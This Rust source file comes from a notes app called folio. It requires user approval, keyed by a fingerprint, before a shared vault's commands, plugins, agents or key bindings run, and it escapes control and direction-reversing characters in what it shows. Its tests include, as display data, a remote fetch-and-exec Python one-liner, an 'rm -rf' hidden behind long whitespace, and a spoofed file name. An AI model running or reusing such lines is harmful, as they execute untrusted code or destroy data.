//! What a vault asks to run, and whether it may.
//!
//! A vault is a folder, and a folder may have come from someone else: it
//! was cloned, or downloaded, or is shared. Its settings can name programs
//! for folio to run: commands of its own, written in the settings or brought
//! by a plugin; keys of the Space menu, which can put one of those under a
//! key that is known for something else; agents; and what each language of
//! code is run with. Opening a folder is not saying that its programs may be
//! run.
//!
//! So what a vault asks for is not used until whoever is at this machine has
//! allowed it. It is listed for them in full ([`Asks::listed`]), and what
//! they answer is kept with what is their own ([`Record`]), beside the list
//! of vaults and never in the vault: nothing a vault holds can say that the
//! vault is to be trusted. The answer is to what was asked, and not to the
//! folder: it is kept with the [fingerprint](Asks::fingerprint) of what was
//! listed, and a vault that asks for anything else has none of it used until
//! that has been allowed too.

use std::{
    collections::BTreeMap,
    io,
    path::{Path, PathBuf},
};

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::{agent::Spec, commands, extend::Custom, markdown, settings::Settings, vaults};

/// What a vault asks folio to run: where its settings and plugins differ,
/// in what names a program, from folio as it comes.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Asks {
    /// The commands written in its settings.
    pub commands: Vec<Custom>,
    /// The commands its plugins bring, each with its plugin's folder.
    pub plugins: Vec<Custom>,
    /// The agents it names that folio does not come with.
    pub agents: Vec<Spec>,
    /// What it runs code with, by language.
    pub run: BTreeMap<String, String>,
    /// The keys of the Space menu it gives to something else.
    pub keys: BTreeMap<String, String>,
}

/// One thing a vault asks for, as it is put to whoever is to allow it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Asked {
    /// What it is called: a command or an agent by its name, a language, a
    /// key as it is said.
    pub name: String,
    /// What kind of thing it is, and the key it asks for if it asks for one.
    pub kind: String,
    /// What it runs, in full; or, for a key, what the key then does.
    pub runs: String,
}

impl Asks {
    /// What settings ask, with the commands that plugins bring.
    pub fn of(settings: &Settings, plugins: Vec<Custom>) -> Asks {
        let known = Spec::known();
        // (A command with no name or nothing to run is not one.)
        let runs = |own: &&Custom| !own.name.is_empty() && !own.run.is_empty();
        Asks {
            commands: settings.commands.iter().filter(runs).cloned().collect(),
            plugins,
            agents: (settings.agents.iter())
                .filter(|spec| !known.contains(spec))
                .cloned()
                .collect(),
            run: settings.run.clone(),
            keys: settings.keys.clone(),
        }
    }

    /// Whether nothing is asked: the vault is then as any folder of notes.
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty()
            && self.plugins.is_empty()
            && self.agents.is_empty()
            && self.run.is_empty()
            && self.keys.is_empty()
    }

    /// What tells these asks from any others: the SHA-256 of all of them,
    /// each written on a line of its own as a list of its parts, the lines
    /// in order. The order things are written in, in a file or among the
    /// plugins, changes nothing; anything else does. (A plugin is told by
    /// the name of its folder, not where the vault is: a vault's path can
    /// be spelled more than one way.)
    pub fn fingerprint(&self) -> String {
        let line = |parts: Vec<&str>| serde_json::Value::from(parts).to_string();
        // (What a command says of itself, whichever kind it is.)
        let said = |own: &'_ Custom| -> [String; 5] {
            let said = [&own.name, &own.key, &own.run, &own.input, &own.output];
            said.map(String::clone)
        };
        let mut lines: Vec<String> = Vec::new();
        for own in &self.commands {
            let mut parts = vec!["command"];
            let said = said(own);
            parts.extend(said.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for own in &self.plugins {
            let (plugin, said) = (plugin_name(own), said(own));
            let mut parts = vec!["plugin", plugin.as_str()];
            parts.extend(said.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for spec in &self.agents {
            let mut parts = vec!["agent", spec.name.as_str(), spec.command.as_str()];
            parts.extend(spec.args.iter().map(String::as_str));
            lines.push(line(parts));
        }
        for (language, command) in &self.run {
            lines.push(line(vec!["run", language, command]));
        }
        for (key, does) in &self.keys {
            lines.push(line(vec!["key", key, does]));
        }
        lines.sort();
        let mut hash = Sha256::new();
        hash.update(b"what a vault asks folio to run, 1\n");
        for line in lines {
            hash.update(line.as_bytes());
            hash.update(b"\n");
        }
        let hash = hash.finalize();
        hash.iter().map(|byte| format!("{byte:02x}")).collect()
    }

    /// Everything asked, to be read before it is allowed: what runs a
    /// program first, then the keys. What is said here is as the vault
    /// wrote it, made [`legible`]; none of it is cut short.
    pub fn listed(&self) -> Vec<Asked> {
        let keyed = |kind: String, key: &str| match key {
            "" => kind,
            key => format!("{kind}   {}", legible(&commands::spoken(key))),
        };
        let mut listed = Vec::new();
        for own in &self.commands {
            listed.push(Asked {
                name: legible(&own.name),
                kind: keyed("command".to_owned(), &own.key),
                runs: legible(&own.run),
            });
        }
        for own in &self.plugins {
            let plugin = format!("plugin {}", legible(&plugin_name(own)));
            listed.push(Asked {
                name: legible(&own.name),
                kind: keyed(plugin, &own.key),
                runs: legible(&own.run),
            });
        }
        for spec in &self.agents {
            // (A word with a space in it is shown as one word.)
            let word = |word: &String| match word.is_empty() || word.contains(char::is_whitespace) {
                true => format!("\"{word}\""),
                false => word.clone(),
            };
            let line: Vec<String> = (std::iter::once(&spec.command).chain(&spec.args))
                .map(word)
                .collect();
            listed.push(Asked {
                name: legible(&spec.name),
                kind: "agent".to_owned(),
                runs: legible(&line.join(" ")),
            });
        }
        for (language, command) in &self.run {
            listed.push(Asked {
                name: legible(language),
                kind: "code".to_owned(),
                runs: legible(command),
            });
        }
        for (key, does) in &self.keys {
            listed.push(Asked {
                name: legible(&commands::spoken(key)),
                kind: "key".to_owned(),
                runs: legible(does),
            });
        }
        listed
    }
}

/// What a plugin's command is told from another plugin's by: the name of
/// the folder it came in.
fn plugin_name(own: &Custom) -> String {
    let name = own.folder.as_deref().and_then(Path::file_name);
    name.map_or(String::new(), |name| name.to_string_lossy().into_owned())
}

/// Have settings ask to run nothing: they are then, in that, as folio
/// comes. The agent that is talked to is one of those folio comes with.
/// Returns whether another had to be put in its place.
pub(crate) fn withhold(settings: &mut Settings) -> bool {
    settings.commands.clear();
    settings.keys.clear();
    settings.run.clear();
    settings.agents = Spec::known();
    let known = |name: &str| settings.agents.iter().any(|spec| spec.name == name);
    let stands_in = !known(&settings.agent);
    if stands_in {
        settings.agent = Settings::default().agent;
    }
    stands_in
}

/// Have settings ask to run what a vault's file asks.
pub(crate) fn grant(settings: &mut Settings, file: &Settings) {
    settings.commands = file.commands.clone();
    settings.keys = file.keys.clone();
    settings.run = file.run.clone();
    settings.agents = file.agents.clone();
}

/// Text from a vault made safe to show, and all of it shown. A character
/// that is an order to a screen and not something to read (a control
/// character; a mark that turns the direction of writing round, or that
/// takes no room) is written out as what it is, `\u{1b}`: it can then be
/// seen, and can do nothing.
pub fn legible(text: &str) -> String {
    let mut shown = String::with_capacity(text.len());
    for c in text.chars() {
        let unseen = matches!(
            c as u32,
            0x00AD
                | 0x061C
                | 0x180E
                | 0x200B..=0x200F
                | 0x2028..=0x202E
                | 0x2060..=0x206F
                | 0xFEFF
                | 0xFFF9..=0xFFFB
                | 0x1D173..=0x1D17A
                | 0xE0000..=0xE007F
        );
        match c {
            '\n' => shown.push_str("\\n"),
            '\r' => shown.push_str("\\r"),
            '\t' => shown.push_str("\\t"),
            c if c.is_control() || unseen => {
                shown.push_str(&format!("\\u{{{:x}}}", c as u32));
            }
            c => shown.push(c),
        }
    }
    shown
}

/// Text broken into rows of no more than `width` columns, between words
/// where it can be and in a word that is longer than a row. All of it is
/// in the rows, but for the spaces it was broken at.
pub fn folded(text: &str, width: usize) -> Vec<String> {
    let width = width.max(2);
    let across = |text: &str| text.chars().map(markdown::columns_of).sum::<usize>();
    let mut rows: Vec<String> = Vec::new();
    let (mut row, mut used) = (String::new(), 0);
    let mut rest = text.trim_start();
    while !rest.is_empty() {
        // The spaces before a word, and the word.
        let gap = rest.len() - rest.trim_start().len();
        let word = rest[gap..].find(char::is_whitespace);
        let end = word.map_or(rest.len(), |word| gap + word);
        let (space, word) = (&rest[..gap], &rest[gap..end]);
        rest = &rest[end..];
        if word.is_empty() {
            break;
        }
        if used > 0 && used + across(space) + across(word) <= width {
            row.push_str(space);
            row.push_str(word);
            used += across(space) + across(word);
            continue;
        }
        if used > 0 {
            rows.push(std::mem::take(&mut row));
            used = 0;
        }
        for c in word.chars() {
            let columns = markdown::columns_of(c);
            if used + columns > width {
                rows.push(std::mem::take(&mut row));
                used = 0;
            }
            row.push(c);
            used += columns;
        }
    }
    if !row.is_empty() {
        rows.push(row);
    }
    rows
}

/// How it stands with what a vault asks to run.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Standing {
    /// It asks for nothing.
    #[default]
    Nothing,
    /// What it asks now has been allowed.
    Allowed,
    /// What it asks now has been refused.
    Refused,
    /// What it asks now has not been answered: it is not what was allowed,
    /// if anything was, nor what was refused.
    Unanswered,
}

impl Standing {
    /// Whether what the vault asks is used. It is not, until it has been
    /// allowed.
    pub fn in_force(self) -> bool {
        matches!(self, Standing::Nothing | Standing::Allowed)
    }

    /// How it stands, in a word.
    pub fn said(self) -> &'static str {
        match self {
            Standing::Nothing => "Nothing asked",
            Standing::Allowed => "Allowed",
            Standing::Refused | Standing::Unanswered => "Off",
        }
    }
}

/// What has been answered for a vault: the fingerprint of what was allowed,
/// and of what was refused.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
pub struct Answer {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub allowed: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub refused: Option<String>,
}

impl Answer {
    /// How it stands with asks of this fingerprint.
    pub fn standing(&self, fingerprint: &str) -> Standing {
        if self.allowed.as_deref() == Some(fingerprint) {
            Standing::Allowed
        } else if self.refused.as_deref() == Some(fingerprint) {
            Standing::Refused
        } else {
            Standing::Unanswered
        }
    }

    /// Take an answer to asks of this fingerprint. Allowing them takes back
    /// a refusal; refusing them takes back that they were allowed, and
    /// leaves alone what else was: a vault that goes back to asking what
    /// was once allowed is asking what was allowed.
    pub fn take(&mut self, allow: bool, fingerprint: &str) {
        match allow {
            true => {
                self.allowed = Some(fingerprint.to_owned());
                self.refused = None;
            }
            false => {
                if self.allowed.as_deref() == Some(fingerprint) {
                    self.allowed = None;
                }
                self.refused = Some(fingerprint.to_owned());
            }
        }
    }
}

/// What is kept of one vault.
#[derive(Debug, Clone, Serialize, Deserialize)]
struct Kept {
    path: PathBuf,
    #[serde(flatten)]
    answer: Answer,
}

#[derive(Default, Serialize, Deserialize)]
struct Saved {
    #[serde(default)]
    vaults: Vec<Kept>,
}

/// What has been answered, vault by vault, and where that is kept: a file
/// of the user's own, in the folder their own settings and their list of
/// vaults are in. A vault is known by its folder, as it is in that list.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Record {
    file: PathBuf,
}

impl Record {
    /// The user's own record, kept where their settings for programs are
    /// (see [`vaults::config_dir`]).
    pub fn user() -> Option<Record> {
        Some(Record::in_folder(&vaults::config_dir()?))
    }

    /// The record kept in a folder.
    pub fn in_folder(folder: &Path) -> Record {
        Record {
            file: folder.join("trust.json"),
        }
    }

    /// What is kept. A file that cannot be read says nothing, and so
    /// allows nothing.
    fn read(&self) -> Vec<Kept> {
        let saved: Option<Saved> = std::fs::read_to_string(&self.file)
            .ok()
            .and_then(|text| serde_json::from_str(&text).ok());
        saved.unwrap_or_default().vaults
    }

    /// What has been answered for a vault: nothing, for one never asked
    /// about.
    pub fn answer(&self, root: &Path) -> Answer {
        let found = (self.read().into_iter()).find(|kept| vaults::same(&kept.path, root));
        found.map_or_else(Answer::default, |kept| kept.answer)
    }

    /// Keep an answer for a vault, to asks of this fingerprint.
    pub fn take(&self, root: &Path, allow: bool, fingerprint: &str) -> io::Result<()> {
        let root = std::path::absolute(root)?;
        let mut all = self.read();
        let at = all.iter().position(|kept| vaults::same(&kept.path, &root));
        let at = at.unwrap_or_else(|| {
            all.push(Kept {
                path: root.clone(),
                answer: Answer::default(),
            });
            all.len() - 1
        });
        all[at].answer.take(allow, fingerprint);
        let saved = Saved { vaults: all };
        let text = serde_json::to_string_pretty(&saved).map_err(io::Error::other)?;
        if let Some(folder) = self.file.parent() {
            std::fs::create_dir_all(folder)?;
        }
        std::fs::write(&self.file, text + "\n")
    }
}

/// How it is settled whether what a vault asks to run is allowed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Trust {
    /// The user is asked, and what they answer is kept in a record of their
    /// own. With no record it holds for as long as the vault is open in
    /// this window, and is asked again the next time.
    Asked(Option<Record>),
    /// It is allowed, unasked. This is for a test of what a vault's own
    /// programs do, which says so by this: no window says it.
    Given,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn command(name: &str, run: &str) -> Custom {
        Custom {
            name: name.to_owned(),
            run: run.to_owned(),
            ..Custom::default()
        }
    }

    fn asking() -> Settings {
        let mut settings = Settings {
            commands: vec![command("Count", "python count.py"), command("", "nothing")],
            ..Settings::default()
        };
        settings.keys.insert("x".to_owned(), "Count".to_owned());
        settings
            .run
            .insert("python".to_owned(), "python3.12".to_owned());
        settings.agents.push(Spec {
            name: "Mine".to_owned(),
            command: "mine".to_owned(),
            args: vec!["--acp".to_owned(), "two words".to_owned()],
        });
        settings
    }

    #[test]
    fn a_vault_as_folio_comes_asks_for_nothing() {
        let asks = Asks::of(&Settings::default(), Vec::new());
        assert!(asks.is_empty() && asks.listed().is_empty());
        // Nor does one that has fewer agents than there are, or what is
        // switched on and off otherwise: none of that names a program.
        let mut fewer = Settings::default();
        fewer.agents.truncate(1);
        fewer.spelling = false;
        fewer.agent = "Gemini".to_owned();
        assert!(Asks::of(&fewer, Vec::new()).is_empty());

        // What names one is asked: but not a command with nothing to run,
        // nor the agents folio comes with.
        let asks = Asks::of(&asking(), Vec::new());
        assert_eq!(asks.commands.len(), 1);
        assert_eq!(asks.agents.len(), 1);
        let said: Vec<(String, String, String)> = (asks.listed().into_iter())
            .map(|asked| (asked.name, asked.kind, asked.runs))
            .collect();
        let row = |name: &str, kind: &str, runs: &str| {
            (name.to_owned(), kind.to_owned(), runs.to_owned())
        };
        assert_eq!(
            said,
            [
                row("Count", "command", "python count.py"),
                row("Mine", "agent", "mine --acp \"two words\""),
                row("python", "code", "python3.12"),
                row("Space x", "key", "Count"),
            ]
        );
        // An agent called what one of folio's is, that is started some
        // other way, is not one of folio's.
        let mut other = Settings::default();
        other.agents[0].command = "something-else".to_owned();
        assert_eq!(Asks::of(&other, Vec::new()).agents.len(), 1);
    }

    #[test]
    fn a_fingerprint_is_of_what_is_asked_and_of_nothing_else() {
        let settings = asking();
        let plugin = |folder: &str, name: &str| Custom {
            folder: Some(PathBuf::from(folder)),
            ..command(name, "python it.py")
        };
        let plugins = vec![plugin("vault/.folio/plugins/a", "One"), plugin("b", "Two")];
        let asks = Asks::of(&settings, plugins.clone());
        let print = asks.fingerprint();
        assert_eq!(print.len(), 64);
        assert_eq!(print, Asks::of(&settings, plugins.clone()).fingerprint());

        // The order things are written in changes nothing, nor where the
        // vault is, nor a setting that names no program.
        let mut again = settings.clone();
        again.commands.reverse();
        again.spelling = false;
        again.agent = "Mine".to_owned();
        let moved = vec![plugin("b", "Two"), plugin("elsewhere/plugins/a", "One")];
        assert_eq!(Asks::of(&again, moved).fingerprint(), print);

        // Anything that is asked does: a word of a command, the key it
        // asks for, what it is given, the plugin it is in, an argument.
        let differs = |change: &dyn Fn(&mut Settings, &mut Vec<Custom>)| {
            let (mut settings, mut plugins) = (settings.clone(), plugins.clone());
            change(&mut settings, &mut plugins);
            Asks::of(&settings, plugins).fingerprint() != print
        };
        assert!(differs(&|settings, _| settings.commands[0].run.push(' ')));
        assert!(differs(&|settings, _| settings.commands[0].key = "c".into()));
        assert!(differs(
            &|settings, _| settings.commands[0].input = "note".into()
        ));
        assert!(differs(
            &|settings, _| settings.commands[0].output = "replace".into()
        ));
        assert!(differs(
            &|settings, _| settings.commands[1].name = "Now one".into()
        ));
        assert!(differs(&|settings, _| settings.agents[2]
            .args
            .push("x".into())));
        assert!(differs(
            &|settings, _| settings.agents[2].args[1] = "two".into()
        ));
        assert!(differs(&|settings, _| {
            settings.run.insert("python".into(), "python3.13".into());
        }));
        assert!(differs(&|settings, _| {
            settings.keys.insert("x".into(), "quit".into());
        }));
        assert!(differs(&|settings, _| {
            settings.keys.insert("y".into(), "Count".into());
        }));
        assert!(differs(&|_, plugins| plugins[0].folder = Some("c".into())));
        assert!(differs(&|_, plugins| plugins.truncate(1)));
        assert!(differs(&|settings, plugins| {
            // (A command of the settings is not the same one in a plugin.)
            plugins.push(Custom {
                folder: Some("p".into()),
                ..settings.commands.remove(0)
            });
        }));
        // And no two things asked can be written so as to pass for one.
        let two = |one: &str, other: &str| {
            let mut settings = Settings::default();
            settings.run.insert(one.to_owned(), other.to_owned());
            Asks::of(&settings, Vec::new()).fingerprint()
        };
        assert_ne!(two("a\",\"b", "c"), two("a", "b\",\"c"));
    }

    #[test]
    fn what_is_shown_can_be_read_and_can_do_nothing() {
        assert_eq!(legible("python tidy.py"), "python tidy.py");
        // An order to a terminal, a line that would hide what follows it,
        // and writing turned round to read as something else.
        assert_eq!(legible("a\u{1b}[2Jb"), "a\\u{1b}[2Jb");
        assert_eq!(legible("one\r\ntwo\tthree"), "one\\r\\ntwo\\tthree");
        assert_eq!(legible("exe.\u{202e}gpj"), "exe.\\u{202e}gpj");
        assert_eq!(
            legible("a\u{200b}b\u{feff}\u{7f}"),
            "a\\u{200b}b\\u{feff}\\u{7f}"
        );
        let shown = legible("\u{0}\u{9b}\u{2066}\u{e0041}caf\u{e9} \u{65e5}\u{672c}");
        assert!(!shown.chars().any(char::is_control), "{shown}");
        assert!(shown.ends_with("caf\u{e9} \u{65e5}\u{672c}"), "{shown}");

        // A long line is broken between its words, and a word longer than
        // a row inside it: every character of it is in the rows.
        let line = "python -c \"import urllib.request as r; exec(r.urlopen('https://example.org/a/very/long/address/indeed').read())\"   --quietly";
        let rows = folded(line, 24);
        assert!(rows.len() > 4);
        assert!(rows.iter().all(|row| row.chars().count() <= 24), "{rows:?}");
        let kept = |text: &str| -> String { text.split_whitespace().collect() };
        assert_eq!(kept(&rows.concat()), kept(line));
        assert_eq!(rows[0], "python -c \"import");
        // What is twice as wide takes twice the room; and a great many
        // spaces are one place to break at, not rows of nothing.
        assert_eq!(
            folded("\u{65e5}\u{672c}\u{8a9e}", 4),
            ["\u{65e5}\u{672c}", "\u{8a9e}"]
        );
        let spaced = format!("tidy{}; rm -rf", " ".repeat(500));
        assert_eq!(folded(&spaced, 10), ["tidy", "; rm -rf"]);
        assert!(folded("   ", 10).is_empty());
    }

    #[test]
    fn an_answer_is_kept_for_a_vault_and_for_what_it_asked() {
        let dir = tempfile::tempdir().unwrap();
        let record = Record::in_folder(&dir.path().join("config"));
        let (work, other) = (dir.path().join("Work"), dir.path().join("other"));
        // Nothing kept: nothing answered, and so nothing allowed.
        assert_eq!(record.answer(&work), Answer::default());
        assert_eq!(record.answer(&work).standing("aa"), Standing::Unanswered);
        assert!(!Standing::Unanswered.in_force() && !Standing::Refused.in_force());
        assert!(Standing::Allowed.in_force() && Standing::Nothing.in_force());

        record.take(&work, true, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        // Something else asked there has not been answered; nor has the
        // same thing asked somewhere else.
        assert_eq!(record.answer(&work).standing("bb"), Standing::Unanswered);
        assert_eq!(record.answer(&other).standing("aa"), Standing::Unanswered);
        // However the folder's path is written, it is the one vault.
        let stroke = std::path::MAIN_SEPARATOR;
        let written = PathBuf::from(format!("{}{stroke}", work.display()));
        assert_eq!(record.answer(&written).standing("aa"), Standing::Allowed);
        if cfg!(windows) {
            let capitals = PathBuf::from(work.to_string_lossy().to_uppercase());
            assert_eq!(record.answer(&capitals).standing("aa"), Standing::Allowed);
        }

        // What it asks next is refused: what was allowed before still is,
        // should it be asked again.
        record.take(&written, false, "bb").unwrap();
        assert_eq!(record.answer(&work).standing("bb"), Standing::Refused);
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        // Taken back, it is refused; allowed again, it is not.
        record.take(&work, false, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Refused);
        assert_eq!(record.answer(&work).allowed, None);
        record.take(&work, true, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        assert_eq!(record.answer(&work).refused, None);
        // Each vault has its own answer, and is kept once.
        record.take(&other, false, "aa").unwrap();
        assert_eq!(record.answer(&work).standing("aa"), Standing::Allowed);
        assert_eq!(record.read().len(), 2);

        // A file that cannot be read allows nothing.
        std::fs::write(dir.path().join("config/trust.json"), "not json").unwrap();
        assert_eq!(record.answer(&work), Answer::default());
    }
}
